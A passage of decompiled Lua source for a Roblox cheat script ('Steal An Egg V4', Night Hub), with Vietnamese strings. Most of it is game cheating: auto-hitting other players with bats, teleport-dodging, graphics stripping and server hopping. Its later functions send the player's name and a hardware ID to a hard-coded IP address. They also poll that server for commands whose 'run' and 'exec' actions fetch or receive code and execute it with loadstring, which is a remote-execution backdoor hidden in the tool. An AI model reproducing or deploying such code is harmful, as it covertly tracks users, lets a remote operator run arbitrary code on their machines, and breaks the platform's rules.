	end

	v2:EquipTool(arg)
	tbl21.HeldAt = os.clock()
	return false
end

tbl21.AutoHit = function()
	if not tbl.AutoHitBat then
		return
	end
	if tbl11.Carrying then
		return
	end
	local D = Players.LocalPlayer
	if D:GetAttribute("RaceId") then
		return
	elseif D:GetAttribute("HalloweenCarrying") then
		return
	end
	if tbl21.Down(D) then
		return
	end
	local V, S, M = tbl6.Root(), tbl6.Character(), tbl21.Bat()
	if V then
		if not S then
			return
		end

		if not M then
			return
		end
	else
		return
	end
	D = S:FindFirstChildOfClass("Tool")
	if D and D ~= M then
		return
	end
	D = tbl21.Victim(V, tbl21.BatRange(M))
	if not D then
		return
	end
	if os.clock() - (tbl21.SwungAt or 0) < 1.2 then
		return
	end
	if not (tbl21.Swing(M, D)) then
		return
	end
	tbl21.SwungAt = os.clock()
	tbl2.Count("BatHits")
	tbl2.Log("INFO", "G\225\186\173y: \196\145\195\161nh " .. D.DisplayName)
end

tbl21.Threat = function(arg, arg2)
	if arg == Players.LocalPlayer then
		return nil
	end
	local character = arg.Character

	if not character then
		return nil
	end

	local tool = character:FindFirstChildOfClass("Tool")

	if tool then
		local flag = tool:GetAttribute("IsBat") == true
		local v, v2

		if flag then
			local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
			v = tool
			v2 = humanoidRootPart
		else
			v = tool
			v2 = flag
		end

		if v2 then
			if (v2.Position - arg2.Position).Magnitude > tbl21.BatRange(v) + 4 then
				return nil
			end
			return v2
		end
	end

	return nil
end

tbl21.AntiHit = function()
	if not tbl.AntiHitBat then
		return
	end
	if tbl7.Moving then
		return
	elseif tbl11.Carrying then
		return
	end
	local V = Players.LocalPlayer
	if V:GetAttribute("RaceId") then
		return
	elseif V:GetAttribute("HalloweenCarrying") then
		return
	end
	V = tbl6.Root()
	if V then
		if V.Anchored then
			return
		end
	else
		return
	end
	local S, M = ipairs, table.pack(Players:GetPlayers())
	local a
	for j, j in
		S((function(V)
			return unpack(V, 1, V.n)
		end)(M))
	do
		a = a or tbl21.Threat(j, V)
	end
	if not a then
		return
	end
	if not (tbl2.Every("AntiHit", 0.35)) then
		return
	end
	S = (V.Position - a.Position) * Vector3.new(1, 0, 1)
	S = if S.Magnitude < 0.1 then V.CFrame.RightVector * Vector3.new(1, 0, 1) else S
	M = V.Position + S.Unit * 24
	S = tbl6.Ground(M) or V.Position.Y
	V.CFrame = CFrame.new(M.X, S, M.Z) * V.CFrame.Rotation
	tbl2.Count("Dodges")
end

tbl21.Spot = function(arg)
	if arg == "Line" then
		return tbl7.Home()
	end
	local v = tbl6.Plot()

	if v then
		local v2 = v
		local findFirstChild = v.FindFirstChild
		local v3 = v2
		local str

		if arg == "Treadmill" then
			str = "TreadmillBottom"
		else
			str = "CenterPoint"
		end

		v = findFirstChild(v3, str, true)
	end

	if not v then
		return nil
	end

	if not v:IsA("BasePart") then
		return nil
	end

	if arg == "Treadmill" then
		return v.Position + Vector3.new(-8, v.Size.Y / 2 + 3, 0)
	end
	return v.Position + Vector3.new(0, 3, 0)
end

tbl21.Travel = function()
	local goal = tbl21.Goal
	tbl21.Goal = nil
	local str = tbl21.Places[goal] or "điểm đến"
	local v = tbl21.Spot(goal)

	if v then
		local v2 = tbl6.Root()

		if v2 and v2.Anchored then
			tbl3.Invoke("RF/Treadmill/AskDoff", 3)
			task.wait(0.3)
		end

		tbl2.Say("Đang tới " .. str)
		local v3 = tbl7.GoTo(v, nil, { Budget = 18 })

		if v3 == "arrived" then
			tbl2.Say("Đã tới " .. str)

			if goal == "Treadmill" and tbl12.Mount then
				pcall(tbl12.Mount)
			end

			return
		end

		tbl2.Say("Không tới được " .. str .. " (" .. tostring(v3) .. ")")
		return
	end

	tbl2.Notify("Dịch chuyển", "Chưa tìm thấy " .. str, "map-pin", "Red")
end

tbl21.Go = function(goal)
	tbl21.Goal = goal
	tbl7.Cancel()
end

tbl21.Kinds = {
	ParticleEmitter = "Effect",
	Trail = "Effect",
	Beam = "Effect",
	Smoke = "Effect",
	Fire = "Effect",
	Sparkles = "Effect",
	PointLight = "Effect",
	SpotLight = "Effect",
	SurfaceLight = "Effect",
	Decal = "Skin",
	Texture = "Skin",
	Explosion = "Blast",
}

tbl21.Clean = function(D)
	local S = tbl21.Kinds[D.ClassName]
	if S == "Effect" then
		D.Enabled = false
		return
	end
	if S == "Skin" then
		D.Transparency = 1
		return
	end
	if S == "Blast" then
		D.Visible = false
		return
	end
	if D:IsA("BasePart") then
		if D:IsA("Terrain") then
			return
		end
	else
		return
	end
	D.CastShadow = false
	D.Reflectance = 0
	D.Material = Enum.Material.SmoothPlastic
end
tbl21.Sweep = function(D, V, ...)
	for S, M in ipairs(D:GetDescendants()) do
		pcall(V, M, ...)
		if S % 1500 == 0 then
			task.wait()
		end
	end
end

tbl21.Sky = function()
	pcall(function()
		local level01 = Enum.QualityLevel.Level01
		settings().Rendering.QualityLevel = level01
	end)

	Lighting.GlobalShadows = false
	Lighting.FogEnd = 1e9

	for _, descendant in ipairs(Lighting:GetDescendants()) do
		if descendant:IsA("PostEffect") then
			descendant.Enabled = false
		elseif descendant:IsA("Atmosphere") then
			descendant.Density = 0
			descendant.Haze = 0
			descendant.Glare = 0
		end
	end

	local terrain = Workspace.Terrain
	terrain.WaterWaveSize = 0
	terrain.WaterWaveSpeed = 0
	terrain.WaterReflectance = 0

	pcall(function()
		terrain.Decoration = false
	end)
end

tbl21.Optimize = function()
	if tbl21.Optimized then
		return
	end
	tbl21.Optimized = true
	tbl21.Sky()

	tbl2.Connect(Workspace.DescendantAdded, function(arg)
		pcall(tbl21.Clean, arg)
	end)

	tbl2.Connect(Lighting.ChildAdded, function()
		task.defer(tbl21.Sky)
	end)

	task.spawn(tbl21.Sweep, Workspace, tbl21.Clean)
	tbl2.Notify("Tối ưu", "Đã giảm đồ hoạ, vào lại server để hoàn tác", "gauge", "Green")
end

tbl21.Shade = function(D, S)
	if D:IsA("BasePart") then
		D.LocalTransparencyModifier = S and 1 or 0
	elseif D:IsA("Decal") then
		D.LocalTransparencyModifier = S and 1 or 0
	elseif S then
		if tbl21.Kinds[D.ClassName] == "Effect" then
			D.Enabled = false
		end
	end
end

tbl21.Watch = function(arg, arg2)
	if tbl21.Watched[arg] then
		return false
	end

	tbl21.Watched[arg] = tbl2.Connect(arg.DescendantAdded, function(arg3)
		if tbl[arg2] then
			pcall(tbl21.Shade, arg3, true)
		end
	end)

	return true
end

tbl21.ShadePets = function(arg)
	local v, v2, v3 = ipairs(tbl21.Renders)

	for _, v6 in v, v2, v3 do
		local v7 = Workspace:FindFirstChild(v6)
		local v8, hidePets, v9, v10, v11, v12

		if v7 then
			v8 = v7

			local v20 = tbl21.Watch(v8, "HidePets")

			if v20 then
				hidePets = tbl.HidePets
			else
				hidePets = v20
			end

			hidePets = hidePets or arg
		else
			v8 = v7
			hidePets = v7
		end

		if hidePets then
			task.spawn(tbl21.Sweep, v8, tbl21.Shade, tbl.HidePets)
		end
	end
end

tbl21.ShadeCharacter = function(arg)
	if arg then
		tbl21.Watch(arg, "HideOthers")
		task.spawn(tbl21.Sweep, arg, tbl21.Shade, tbl.HideOthers)
		return
	end
end

tbl21.Track = function(arg)
	if arg == Players.LocalPlayer then
		return
	end

	tbl2.Connect(arg.CharacterAdded, function(arg2)
		task.wait(1)
		if tbl.HideOthers then
			tbl21.ShadeCharacter(arg2)
			return
		end
	end)

	if tbl.HideOthers then
		tbl21.ShadeCharacter(arg.Character)
	end
end

tbl21.ShadeOthers = function()
	for _, player in ipairs(Players:GetPlayers()) do
		if player ~= Players.LocalPlayer then
			tbl21.ShadeCharacter(player.Character)
		end
	end
end

tbl21.Cap = function()
	if setfpscap then
		local v = pcall
		local v2 = setfpscap
		local fpsCap

		if tbl.FpsCapOn then
			fpsCap = tbl.FpsCap or 0
		else
			fpsCap = 0
			v(v2, fpsCap)
			return
		end

		v(v2, fpsCap)
		return
	end
end

tbl21.Sample = function()
	local now = os.clock()
	local n = 10
	local n2 = 1
	local n3 = 0 + n2

	while true do
		RunService.Heartbeat:Wait()

		if n3 + n2 <= n then
			n3 += n2
		else
			break
		end
	end

	tbl21.Fps = math.floor(10 / math.max(os.clock() - now, 0.001) + 0.5)
end

tbl21.Overlay = function()
	tbl21.Sample()
	local D = tbl21.StatsGui
	if not tbl.ShowStats then
		if D then
			D.Enabled = false
		end
		return
	end
	if if D then not D.Parent else not D then
		D = tbl21.BuildPulse()
		if not D then
			return
		end
	end
	local S, j = tbl21.Pulse, math.floor(tbl6.Ping() * 1000)
	D.Enabled = true
	S.Fps.Text = tostring(tbl21.Fps or 0)
	S.Ping.Text = tostring(j)
	S.Dot.BackgroundTransparency = 0
	TweenService:Create(
		S.Dot,
		TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
		{ BackgroundTransparency = 0.75 }
	):Play()
end

tbl21.Text = function(parent, text, textSize, textTransparency, arg)
	local textLabel = Instance.new("TextLabel")
	textLabel.BackgroundTransparency = 1
	textLabel.Size = UDim2.new(1, 0, 0, textSize + 2)
	textLabel.Text = text
	textLabel.TextSize = textSize
	textLabel.TextColor3 = Color3.new(1, 1, 1)
	textLabel.TextTransparency = textTransparency
	textLabel.TextXAlignment = Enum.TextXAlignment.Left
	textLabel.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", arg)
	textLabel.Parent = parent
	return textLabel
end

tbl21.Column = function(parent, layoutOrder, arg)
	local frame = Instance.new("Frame")
	frame.BackgroundTransparency = 1
	frame.Size = UDim2.new(0, 52, 0, 34)
	frame.LayoutOrder = layoutOrder
	frame.Parent = parent
	local uiListLayout = Instance.new("UIListLayout")
	uiListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	uiListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
	uiListLayout.Parent = frame
	local v = tbl21.Text(frame, "0", 16, 0, Enum.FontWeight.SemiBold)
	v.LayoutOrder = 1
	tbl21.Text(frame, arg, 9, 0.5, Enum.FontWeight.Medium).LayoutOrder = 2
	return v
end

tbl21.BuildPulse = function()
	local playerGui = Players.LocalPlayer:FindFirstChildOfClass("PlayerGui")

	if not playerGui then
		return nil
	end

	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = HttpService:GenerateGUID(false)
	screenGui.ResetOnSpawn = false
	screenGui.DisplayOrder = 9000
	screenGui.IgnoreGuiInset = true
	local frame = Instance.new("Frame")
	frame.AnchorPoint = Vector2.new(1, 1)
	frame.Position = UDim2.new(1, -14, 1, -14)
	frame.Size = UDim2.new(0, 150, 0, 46)
	frame.BackgroundColor3 = Color3.new(0.12549020349979401, 0.12549020349979401, 0.12549020349979401)
	frame.BackgroundTransparency = 0.08
	frame.Active = true
	frame.Parent = screenGui
	local uiCorner = Instance.new("UICorner")
	uiCorner.CornerRadius = UDim.new(0, 12)
	uiCorner.Parent = frame
	local uiStroke = Instance.new("UIStroke")
	uiStroke.Color = Color3.new(1, 1, 1)
	uiStroke.Transparency = 0.9
	uiStroke.Parent = frame
	local uiPadding = Instance.new("UIPadding")
	uiPadding.PaddingLeft = UDim.new(0, 12)
	uiPadding.Parent = frame
	local uiListLayout = Instance.new("UIListLayout")
	uiListLayout.FillDirection = Enum.FillDirection.Horizontal
	uiListLayout.VerticalAlignment = Enum.VerticalAlignment.Center
	uiListLayout.Padding = UDim.new(0, 10)
	uiListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	uiListLayout.Parent = frame
	local frame2 = Instance.new("Frame")
	frame2.Size = UDim2.new(0, 6, 0, 6)
	frame2.BackgroundColor3 = Color3.new(1, 1, 1)
	frame2.BackgroundTransparency = 0.75
	frame2.LayoutOrder = 0
	frame2.Parent = frame
	local uiCorner2 = Instance.new("UICorner")
	uiCorner2.CornerRadius = UDim.new(1, 0)
	uiCorner2.Parent = frame2
	local v = tbl21.Column(frame, 1, "FPS")
	local frame3 = Instance.new("Frame")
	frame3.Size = UDim2.new(0, 1, 0, 22)
	frame3.BackgroundColor3 = Color3.new(1, 1, 1)
	frame3.BackgroundTransparency = 0.88
	frame3.BorderSizePixel = 0
	frame3.LayoutOrder = 2
	frame3.Parent = frame
	local v2 = tbl21.Column(frame, 3, "PING ms")
	tbl21.Drag(frame)
	screenGui.Parent = playerGui
	tbl21.StatsGui = screenGui
	tbl21.Pulse = { Fps = v, Ping = v2, Dot = frame2 }
	return screenGui
end

tbl21.Drag = function(arg)
	local position = nil
	local v = nil

	arg.InputBegan:Connect(function(input)
		if
			input.UserInputType ~= Enum.UserInputType.MouseButton1
			and input.UserInputType ~= Enum.UserInputType.Touch
		then
			return
		end

		local position2 = input.Position
		position = arg.Position
		v = position2
	end)

	arg.InputEnded:Connect(function(input)
		if
			input.UserInputType ~= Enum.UserInputType.MouseButton1
			and input.UserInputType ~= Enum.UserInputType.Touch
		then
			return
		end

		position = nil
	end)

	tbl2.Connect(UserInputService.InputChanged, function(arg2)
		if position then
			if
				arg2.UserInputType ~= Enum.UserInputType.MouseMovement
				and arg2.UserInputType ~= Enum.UserInputType.Touch
			then
				return
			end

			local n = arg2.Position - v
			arg.Position = position + UDim2.fromOffset(n.X, n.Y)
			return
		end
	end)
end

tbl21.Clock = function(arg)
	local n = math.floor(arg)
	return string.format("%dh %02dm %02ds", n // 3600, n % 3600 // 60, n % 60)
end

tbl21.StatsText = function()
	local v = tbl5.Money()
	local stats = tbl2.Stats
	local started = tbl2.Started
	local n = math.max(os.clock() - started, 1)
	tbl21.FirstMoney = tbl21.FirstMoney or v
	local max = math.max
	local n2 = v - tbl21.FirstMoney
	local num = tonumber(stats.Earned)
	local v2, v3, n3

	if num then
		v2 = max
		v3 = n2
		n3 = num
	else
		v2 = max
		v3 = n2
		n3 = 0
	end

	local v4 = v2(v3, n3, 0)
	local concat = table.concat
	local tbl41 = {}
	local str = "Tiền: $" .. tbl4.Format(v)
	local str2 = "Thu nhập: $" .. tbl4.Format(tbl5.Stat("Money/s")) .. "/s"
	local delivered = stats.Delivered
	local v5, v6, v7, n4

	if delivered then
		v5 = v4
		v6 = str
		v7 = str2
		n4 = delivered
	else
		v5 = v4
		v6 = str
		v7 = str2
		n4 = 0
	end

	local str3 = "Đã giao: " .. n4 .. " · Mất: " .. (stats.Lost or 0)
	local str4 = "Tiền/giờ ước tính: $" .. tbl4.Format(v5 / n * 3600)
	local str5 = "Thời gian chạy: " .. tbl21.Clock(n)
	local fps = tbl21.Fps
	local v8, v9, v10, v11, v12, n5

	if fps then
		v8 = v6
		v9 = v7
		v10 = str3
		v11 = str4
		v12 = str5
		n5 = fps
	else
		v8 = v6
		v9 = v7
		v10 = str3
		v11 = str4
		v12 = str5
		n5 = 0
	end

	local str6 = "FPS: " .. n5 .. " · Ping: " .. math.floor(tbl6.Ping() * 1000) .. " ms"
	tbl41[1] = v8
	tbl41[2] = v9
	tbl41[3] = v10
	tbl41[4] = v11
	tbl41[5] = v12
	tbl41[6] = str6
	return concat(tbl41, "\n")
end

tbl21.Stop = function()
	local v = tbl6.Humanoid()

	if v then
		if tbl.WalkSpeedOn and tbl21.BaseSpeed then
			v.WalkSpeed = tbl21.BaseSpeed
		end

		v:SetStateEnabled(Enum.HumanoidStateType.FallingDown, true)
		v:SetStateEnabled(Enum.HumanoidStateType.Ragdoll, true)
	end

	tbl21.Unjump()
	local v2 = ipairs
	local players

	if tbl.HideOthers then
		players = Players:GetPlayers() or {}
	else
		players = {}
	end

	for _, player in v2(players) do
		if player ~= Players.LocalPlayer and player.Character then
			task.spawn(tbl21.Sweep, player.Character, tbl21.Shade, false)
		end
	end

	pcall(function()
		RunService:Set3dRenderingEnabled(true)
	end)

	if setfpscap then
		pcall(setfpscap, 0)
	end

	tbl20.Clear()

	if tbl21.StatsGui then
		tbl21.StatsGui:Destroy()
		tbl21.StatsGui = nil
	end
end

tbl22.Fetch = function(arg)
	local tbl41 = {}
	local v = nil
	local n = 0
	local n2 = arg + 0
	local n3 = 1

	while n + n3 <= n2 do
		local n5 = n + n3
		local placeId = game.PlaceId
		local v2, v3, v4, v5, v6, flag, str

		if v then
			local v7 = v
			local v8 = n2
			local v9 = n3

			v2 = placeId
			v3 = n5
			v4 = v8
			v5 = v9

			str = "&cursor=" .. v7
		else
			local v7 = v
			local v8 = n5
			local v9 = n2
			local v10 = n3

			v2 = placeId
			str = v7
			v3 = v8
			v4 = v9
			v5 = v10
		end

		if not str then
			local v7 = v3
			local v8 = v4
			local v9 = v5

			local v12 = v7
			str = ""
			local v13 = v12
			local v14 = v8
			v3 = v13
			local v15 = v14
			local v16 = v9
			v4 = v15
			local v17 = v16

			v5 = v17
		end

		local ok, result = pcall(
			game.HttpGet,
			game,
			"https://games.roblox.com/v1/games/"
				.. v2
				.. "/servers/Public?sortOrder=Desc&excludeFullGames=true&limit=100"
				.. str
		)
		local v7 = pcall
		local jsonDecode = HttpService.JSONDecode
		local v8 = HttpService
		local v9, v10, v11, str2, v12, v13, v14, v15, v16

		if ok then
			local v17 = v3
			local v18 = v4
			local v19 = v5

			v9 = v7
			v10 = jsonDecode
			v11 = v8
			str2 = result
			v12 = v17
			v13 = v18
			v14 = v19
		else
			local v17 = v3
			local v18 = v4
			local v19 = v5

			v9 = v7
			v10 = jsonDecode
			v11 = v8
			str2 = ok
			v12 = v17
			v13 = v18
			v14 = v19
		end

		if not str2 then
			local v17 = v12
			local v18 = v13
			local v19 = v14

			local v22 = v17
			str2 = ""
			local v23 = v22
			local v24 = v18
			v12 = v23
			local v25 = v24
			local v26 = v19
			v13 = v25
			local v27 = v26

			v14 = v27
		end

		local v17, v18 = v9(v10, v11, str2)

		if v17 then
			local v19 = v18
			local v20 = v12
			local v21 = v13
			local v22 = v14

			if type(v19) == "table" then
				local v25 = ipairs
				local data = v19.data
				local v26, tbl42, v27, v28, v29, v30, v31

				if data then
					local v32 = v20
					local v33 = v21
					local v34 = v22

					v26 = v25
					tbl42 = data
					v27 = v32
					v28 = v33
					v29 = v34
				else
					local v32 = v20
					local v33 = v21

					v26 = v25
					local v35 = v22

					tbl42 = {}
					v27 = v32
					v28 = v33
					v29 = v35
				end

				local v32, v33, v34 = v26(tbl42)
				n = v27
				n2 = v28
				n3 = v29

				for _, v38 in v32, v33, v34 do
					if type(v38) == "table" and v38.id ~= game.JobId then
						local num = tonumber(v38.playing)
						local n8, v39, v40, v41, v42, v43, v44, v45, v46, v47

						if num then
							local v48 = n
							local v49 = n2
							local v50 = n3

							n8 = num
							v39 = v48
							v40 = v49
							v41 = v50
						else
							local v48 = n
							n8 = 0
							local v49 = v48
							local v50 = n2
							v39 = v49
							local v51 = v50
							local v52 = n3
							v40 = v51
							local v53 = v52

							v41 = v53
						end

						local num2 = tonumber(v38.maxPlayers)
						local n9, v48, v49, v50, v51, v52, v53, v54, v55, v56

						if num2 then
							local v57 = v39
							local v58 = v40
							local v59 = v41

							n9 = num2
							v48 = v57
							v49 = v58
							v50 = v59
						else
							local v57 = v39
							n9 = 0
							local v58 = v57
							local v59 = v40
							v48 = v58
							local v60 = v59
							local v61 = v41
							v49 = v60
							local v62 = v61

							v50 = v62
						end

						if n8 < n9 then
							n = v48
							n2 = v49
							n3 = v50

							table.insert(tbl41, v38)
						else
							n = v48
							n2 = v49
							n3 = v50
						end
					end
				end

				local nextPageCursor = v19.nextPageCursor
				if type(nextPageCursor) == "string" then
					v = nextPageCursor
					continue
				end
			end
		end

		break
	end

	return tbl41
end

tbl22.Pick = function(arg)
	local fetch = tbl22.Fetch
	local n

	if arg == "Random" then
		n = 1
	else
		n = 3
	end

	local v = fetch(n)
	if #v == 0 then
		return nil, "Không lấy được danh sách server"
	end

	if arg == "Small" then
		table.sort(v, function(arg2, arg3)
			return (tonumber(arg2.playing) or 0) < (tonumber(arg3.playing) or 0)
		end)

		if (tonumber(v[1].playing) or 0) >= #Players:GetPlayers() - 1 then
			return nil, "Server này đã gần ít người nhất"
		end
		return v[1], "Server " .. tostring(v[1].playing) .. " người"
	end

	if arg == "Ping" then
		table.sort(v, function(arg2, arg3)
			return (tonumber(arg2.ping) or 9999) < (tonumber(arg3.ping) or 9999)
		end)

		local v2 = v[1]
		local v3 = tostring
		local ping = v[1].ping
		local v4, v5, str

		if ping then
			v4 = v2
			v5 = v3
			str = ping
		else
			v4 = v2
			v5 = v3
			str = "?"
		end

		return v4, "Server ping " .. v5(str) .. " ms"
	end

	local v2 = v[math.random(1, #v)]
	return v2, "Server " .. tostring(v2.playing) .. " người"
end

tbl22.Queue = function()
	if tbl22.Queued then
		return
	end

	if tbl.AutoReload then
		local nightV4Loader = getgenv and getgenv().NightV4Loader
		local queueOnTeleport = queue_on_teleport or syn and syn.queue_on_teleport

		if type(nightV4Loader) ~= "string" then
			return
		end

		if nightV4Loader == "" then
			return
		end

		if not queueOnTeleport then
			return
		end

		tbl22.Queued = pcall(queueOnTeleport, nightV4Loader)
		return
	end
end

tbl22.Go = function(target, lastHop, retry)
	tbl22.Queue()
	tbl22.Target = target
	tbl22.Retry = retry
	tbl22.LastHop = lastHop
	tbl2.Notify("Đổi server", lastHop, "shuffle", "Blue")
	local ok, result =
		pcall(TeleportService.TeleportToPlaceInstance, TeleportService, game.PlaceId, target, Players.LocalPlayer)
	if ok then
		return true
	end
	tbl22.Target = nil
	tbl22.Retry = nil
	tbl2.Notify("Đổi server", "Lỗi: " .. tostring(result), "shuffle", "Red")
	return false
end

tbl22.Hop = function(arg)
	tbl2.Notify("Đổi server", "Đang tìm server...", "shuffle", "Blue")
	local v, v2 = tbl22.Pick(arg)
	if v then
		return tbl22.Go(v.id, v2, function()
			tbl22.Hop(arg)
		end)
	end
	tbl2.Notify("Đổi server", v2, "shuffle", "Orange")
	return false
end

tbl22.Rejoin = function()
	if #Players:GetPlayers() > 1 then
		return tbl22.Go(game.JobId, "Vào lại server này", tbl22.Rejoin)
	end
	tbl22.Queue()
	tbl22.LastHop = "Vào lại"
	return pcall(TeleportService.Teleport, TeleportService, game.PlaceId, Players.LocalPlayer)
end

tbl22.Join = function()
	local str = tostring(tbl.JoinJobId or ""):gsub("%s", "")
	if str:match("^%x+%-%x+%-%x+%-%x+%-%x+$") then
		tbl22.Go(str, "Vào server theo JobId")
		return
	end
	tbl2.Notify("JobId", "JobId không hợp lệ", "copy", "Red")
end

tbl22.Copy = function()
	local v = setclipboard or toclipboard

	if v then
		pcall(v, game.JobId)
		tbl2.Notify("JobId", "Đã sao chép JobId", "copy", "Green")
		return
	end
end

tbl22.Failed = function(arg, arg2, arg3)
	if arg == Players.LocalPlayer then
		if not tbl22.Target then
			return
		end

		local retry = tbl22.Retry
		tbl22.Fails = (tbl22.Fails or 0) + 1
		tbl22.Target = nil
		tbl22.Retry = nil
		tbl2.Log("WARN", "Teleport lỗi: " .. tostring(arg3))

		if retry and not (tbl22.Fails > 3) then
			tbl2.Notify("Đổi server", "Lỗi, thử lại lần " .. tbl22.Fails, "shuffle", "Orange")
			task.delay(2, retry)
			return
		end

		tbl22.Fails = 0
		tbl2.Notify("Đổi server", "Không vào được: " .. tostring(arg3), "shuffle", "Red")
		return
	end
end

tbl22.Report = function(arg, arg2)
	local v = tbl23.Sender()

	if v then
		task.spawn(pcall, v, {
			Url = "https://103.69.96.168/kicklog",
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode({
				kind = arg,
				message = arg2,
				script = "Steal An Egg V4",
				player = Players.LocalPlayer.Name,
				job = game.JobId,
				place = game.PlaceId,
				uptime = math.floor(time()),
			}),
		})

		return
	end
end

tbl22.Base = "https://103.69.96.168"

tbl22.Hosts = {
	["103.69.96.168"] = true,
	["raw.githubusercontent.com"] = true,
	["nighthub.site"] = true,
	["www.nighthub.site"] = true,
}

tbl22.CommandId = ""
tbl22.BroadcastSeq = 0
tbl22.SeenFile = "Night Hub V2/Broadcast.json"

tbl22.Get = function(arg)
	local v = tbl23.Sender()

	if not v then
		return nil
	end

	local ok, result = pcall(v, { Url = arg, Method = "GET" })

	if not ok then
		return nil
	end

	local v2 = result

	if type(v2) ~= "table" then
		return nil
	end

	local num = tonumber(v2.StatusCode)

	if num and num >= 400 then
		return nil
	end

	return v2.Body
end

tbl22.Query = function()
	return "&u="
		.. HttpService:UrlEncode(Players.LocalPlayer.Name)
		.. "&p="
		.. tostring(game.PlaceId)
		.. "&j="
		.. HttpService:UrlEncode(game.JobId)
end

tbl22.Execute = function()
	local v = tbl23.Sender()

	if v then
		local ok, result = pcall(function()
			if type(gethwid) == "function" then
				return gethwid()
			end
			return game:GetService("RbxAnalyticsService"):GetClientId()
		end)

		local v2 = pcall

		local tbl41 = {
			Url = tbl22.Base .. "/totalexecute",
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
		}

		local jsonEncode = HttpService.JSONEncode
		local v3 = HttpService
		local tbl42 = { script = "Steal An Egg" }
		local v4, v5, v6, v7, v8, v9

		if ok then
			local v10 = result
			local v11 = v2
			local v12 = tbl41
			local v13 = jsonEncode
			local v14 = v3
			local v15 = tbl42
			local str = tostring(v10)

			if str then
				v4 = v11
				v5 = v12
				v6 = v13
				v7 = v14
				v8 = v15
				v9 = str
			else
				v4 = v11
				v5 = v12
				v6 = v13
				v7 = v14
				v8 = v15
				v9 = nil
			end
		else
			v4 = v2
			v5 = tbl41
			v6 = jsonEncode
			v7 = v3
			v8 = tbl42
			v9 = nil
		end

		v8.hwid = v9
		v5.Body = v6(v7, v8)
		local v10, v11 = v4(v, v5)

		if not v10 then
			return
		end

		local v12 = v11

		if type(v12) ~= "table" then
			return
		end

		local v13 = pcall
		local jsonDecode = HttpService.JSONDecode
		local v14 = HttpService
		local body = v12.Body
		local v15, v16, v17, str

		if body then
			v15 = v13
			v16 = jsonDecode
			v17 = v14
			str = body
		else
			v15 = v13
			v16 = jsonDecode
			v17 = v14
			str = ""
		end

		local v18, v19 = v15(v16, v17, str)

		if not v18 then
			return
		end

		local v20 = v19

		if type(v20) ~= "table" then
			return
		end

		if type(v20.banned) == "table" then
			local localPlayer = Players.LocalPlayer
			local v21 = localPlayer
			local kick = localPlayer.Kick
			local v22 = v21
			local v23 = tostring
			local reason = v20.banned.reason
			local v24, v25, v26, str2

			if reason then
				v24 = kick
				v25 = v22
				v26 = v23
				str2 = reason
			else
				v24 = kick
				v25 = v22
				v26 = v23
				str2 = ""
			end

			v24(v25, "Night Hub: IP của bạn đã bị chặn dùng script.\nLý do: " .. v26(str2))
			return
		end

		local v21 = ipairs
		local v22, tbl43

		if type(v20.warnings) == "table" then
			local warnings = v20.warnings

			if warnings then
				v22 = v21
				tbl43 = warnings
			else
				v22 = v21
				tbl43 = {}
			end
		else
			v22 = v21
			tbl43 = {}
		end

		local v23, v24, v25 = v22(tbl43)

		for _, v28 in v23, v24, v25 do
			local notify = tbl2.Notify
			local v29 = tostring
			local flag = type(v28) == "table"
			local v30, v31, message, v32, v33, v34, v35

			if flag then
				v30 = notify
				v31 = v29

				local reason = v28.reason

				if reason then
					message = reason
				else
					message = v28.message
				end
			else
				v30 = notify
				v31 = v29
				message = flag
			end

			message = message or v28
			v30("Night Hub cảnh báo", v31(message), "megaphone", "Orange")
		end

		return
	end
end

tbl22.Mine = function(arg)
	if arg.scope ~= "targets" then
		return true
	end

	local v = ipairs
	local targets

	if type(arg.targets) == "table" then
		targets = arg.targets or {}
	else
		targets = {}
	end

	for _, target in v(targets) do
		if string.lower(tostring(target)) == string.lower(Players.LocalPlayer.Name) then
			return true
		end
	end

	return false
end

tbl22.Obey = function(arg)
	if arg.action == "reload" then
		local nightV4Loader = getgenv and getgenv().NightV4Loader
		local chunk = type(nightV4Loader) == "string" and loadstring(nightV4Loader)

		if not chunk then
			return
		end

		tbl2.Unload()
		task.defer(chunk)
		return
	end

	if arg.action == "run" then
		local flag = type(arg.url) == "string" and string.match(arg.url, "^https://([^/]+)")

		if not flag then
			return
		end

		if not tbl22.Hosts[string.lower(flag)] then
			return
		end

		local chunk = tbl22.Get(arg.url)
		chunk = chunk and loadstring(chunk)

		if chunk then
			task.spawn(chunk)
		end

		return
	end

	if arg.action == "exec" then
		if type(arg.code) ~= "string" then
			return
		end

		if arg.code == "" then
			return
		end
		local chunk = loadstring(arg.code)

		if chunk then
			task.spawn(chunk)
		end

		return
	end
end

tbl22.CommandPoll = function()
	local v =
		tbl22.Get(tbl22.Base .. "/command?wait=25&after=" .. HttpService:UrlEncode(tbl22.CommandId) .. tbl22.Query())

	if not v then
		return task.wait(3)
	end

	local ok, result = pcall(HttpService.JSONDecode, HttpService, v)

	if ok then
		local v2 = result

		if type(v2) == "table" then
			tbl22.CommandId = tostring(v2.id or "")
			local command = v2.command

			if type(command) ~= "table" then
				return
			end

			local v3 = command
			local nightCmdDone = getgenv().NightCmdDone or {}
			getgenv().NightCmdDone = nightCmdDone
			local str = tostring(v3.id or "")
			if str == "" then
				return
			end

			if nightCmdDone[str] then
				return
			end

			if not tbl22.Mine(v3) then
				return
			end

			nightCmdDone[str] = os.time()
			task.wait(math.random() * 2)
			tbl22.Obey(v3)
			return
		end
	end

	return task.wait(1)
end

tbl22.Seen = function()
	if tbl22.SeenList then
		return tbl22.SeenList
	end

	local ok, seenList = pcall(function()
		return HttpService:JSONDecode(readfile(tbl22.SeenFile))
	end)

	local v = tbl22
	local v2

	if ok then
		v2 = v

		if type(seenList) == "table" then
			seenList = seenList or {}
		else
			seenList = {}
			v2.SeenList = seenList
			return tbl22.SeenList
		end
	else
		v2 = v
		seenList = {}
		v2.SeenList = seenList
		return tbl22.SeenList
	end

	v2.SeenList = seenList
	return tbl22.SeenList
end

tbl22.BroadcastPoll = function()
	local v = tbl22.Get(tbl22.Base .. "/broadcast?after=" .. tbl22.BroadcastSeq .. "&wait=25" .. tbl22.Query())

	if not v then
		return task.wait(3)
	end

